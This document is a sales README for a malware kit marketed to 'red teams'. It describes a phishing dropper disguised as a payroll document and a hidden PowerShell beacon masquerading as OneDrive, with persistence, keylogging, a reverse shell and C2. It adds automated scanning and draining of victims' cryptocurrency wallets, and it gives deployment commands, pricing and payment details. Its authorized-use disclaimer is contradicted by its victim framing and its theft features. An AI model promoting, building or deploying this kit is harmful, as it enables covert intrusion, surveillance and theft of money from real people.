# VAULTEXEDGE — one-click persistent access for red teams

**The problem.** Your phishing email gets a click, but what the user gets is a password prompt they can smell. What you want is what APT groups actually do: a click that quietly installs a helper that looks like OneDrive, survives reboots, and gives the operator a command channel.

**VAULTEXEDGE** is that, in three files: a decoil-lookalike stager, a hidden PowerShell beacon masquerading as `Microsoft\OneDrive\SyncHelper`, and a task-runner C2 that fits on a $5 VPS.

> For authorized security testing and licensed red-team engagements only. Buyer is responsible for written permission on any target network.

## What the victim sees vs what happens

| Victim | Implant |
|---|---|
| Double-clicks `Q4-Payroll-Schedule.docx.exe` (or clicks "Open in desktop app" on the phishing page) | `drop.bat` runs with no console window |
| Nothing else, ever | beacon copied to `%LOCALAPPDATA%\Microsoft\OneDrive\SyncHelper.ps1` |
| | scheduled task **"OneDrive Sync Helper"** on logon → survives reboot |
| | POST `/hello` (host, domain\user, OS) then every 60–100 s: keystrokes, foreground window title, CPU |
| | long-polls `/task` → operator has a reverse shell, output POSTed back |

Beacon is TLS 1.2 to a normal HTTPS port — in traffic it is indistinguishable from OneDrive/Teams noise. No new process names: `powershell.exe` hidden, task name borrowed from the real sync client.

## Files

```
payload/beacon.ps1   the implant (keystrokes + window titles + reverse shell + WALLET harvest)
payload/drop.bat     one-click dropper + persistence
payload/stager.txt   one-line stager for the phishing-page macro
c2/c2.py             C2 (+ /api/wallets: victim-exposed crypto addresses)
c2/intercept.py      MATTevo INTERCEPT: scan -> on wallet hit, live balance + drain URI
bin/mattevo          front command: mattevo scan|watch|c2|tunnel|wallet|sweep
```

## MATTevo INTERCEPT (wallet draining, automated)

The beacon walks the victim's browser/wallet app profiles (MetaMask, Exodus,
Trust, Phantom, Chrome/Edge/Brave Local State) and reports **public addresses**.
`mattevo scan` walks every site + every victim, checks each address's
**spendable** balance live (open UTXOs / on-chain wei), and on a hit prints the
INTERCEPT URI — the exact wallet to drain — and queues recon on that box.
`mattevo watch` loops until a hit. One command each:

```bash
mattevo c2 &        # C2 on :8443
mattevo tunnel      # prints the https URL -> put it in drop.bat + stager
mattevo scan        # one full pass, every wallet, live balances
mattevo watch 30    # loop every 30 s until money shows up
mattevo wallet      # current intercept URIs
```

Drain = a signed sweep of the victim's exposed wallet to your runway
(`cashout`); recon commands are queued automatically on the hit so you see what's on the box.

## Deploy in 4 commands

```bash
git clone <this repo> && cd vaultedge
# 1. C2: run the included ghostkey server (or any HTTP listener matching /hello /telemetry /task /result)
python3 ../ghostkey/server.py 8443
# 2. Tunnel: expose it
cloudflared tunnel --url http://localhost:8443      # or ngrok
# 3. Put the URL in payload/drop.bat + stager.txt, rebuild the doc-icon .exe with any RCE-lite packer
# 4. Send. Watch /api/victims.
```

## Buy it

- **$99** — full kit + 30 min setup call (C2 + tunnel + email template).
- **$29** — stager + beacon only, BYO C2.

Pay with **BTC** or **XMR** (invoice on request, paid same day), or PayPal Goods & Services.
Contact: **peakcloudsecurity @ github** or **ghost@mattevo.support**.

BTC receive address (BIP84, watch-only on this machine — mnemonic held offline on paper):
```
bc1qjan3r4qmnd3vrjqxvu8v0dfjx9qe4z6gm3ch3f
```

Built and beacon-tested by a one-person red team in Texas, Dec 2026. EDR-evasion variant and doc-macro packaging available as add-ons.
